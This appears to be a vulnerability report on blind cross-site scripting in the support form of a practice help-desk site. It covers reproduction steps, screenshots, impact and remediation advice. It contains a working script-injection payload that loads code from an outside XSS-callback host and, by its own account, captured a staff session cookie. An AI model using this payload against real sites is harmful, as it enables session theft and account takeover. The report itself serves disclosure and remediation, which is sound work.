## Title
Blind XSS - DeskFlow Help Center
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://deskflow.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the support request submission flow. A submitted payload executes when the ticket is displayed in the staff workspace and sends a callback to an XSS reporting service.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit https://deskflow.pwnedbox.site/ and click **Contact support**.
2. Enter the following payload in the **Your name**, **Subject**, and **Description** fields:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

3. Enter an email address, select a category and priority, and click **Send request**.
4. Sign in to the staff workspace and view the tickets inbox.
5. Check the XSS reporting dashboard for a callback from the staff workspace.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. Deskflow homepage with the **Contact support** link.

<img width="1920" height="966" alt="1" src="https://github.com/user-attachments/assets/dee5bbe8-b277-419c-a6c6-7f8761b68da9" />

2. Support request form containing the payload in three fields.

<img width="1839" height="948" alt="2" src="https://github.com/user-attachments/assets/9d4286cf-9703-4d77-ac77-f9795f8b5e9f" />

3. Request tracking page displaying the submitted ticket.

<img width="1920" height="958" alt="3" src="https://github.com/user-attachments/assets/67e238bb-2287-4b5d-91aa-89b07038d755" />

4. Staff workspace sign-in page.

<img width="1920" height="967" alt="4" src="https://github.com/user-attachments/assets/d4676e94-8aae-4a0e-83e2-e1d98e85033f" />

5. Submitted ticket displayed in the staff inbox.

<img width="1920" height="969" alt="5" src="https://github.com/user-attachments/assets/ffa32ce4-bd5f-41ce-95af-34d37881960b" />

6. XSS reporting dashboard showing callbacks from the staff workspace.

<img width="1920" height="972" alt="6" src="https://github.com/user-attachments/assets/4d54ce76-225b-4ed3-9611-00eca801028a" />

7. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="968" alt="7" src="https://github.com/user-attachments/assets/b4b32279-aac0-491a-ad99-7b87eb9aacb9" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can submit a support request containing JavaScript that executes in a staff member’s browser. The script can access JavaScript-readable cookies, including the captured session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to support request fields displayed in the staff workspace.
2. Render user-supplied content as text rather than HTML.
3. Set session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
4. Implement a restrictive Content Security Policy as an additional layer of protection.
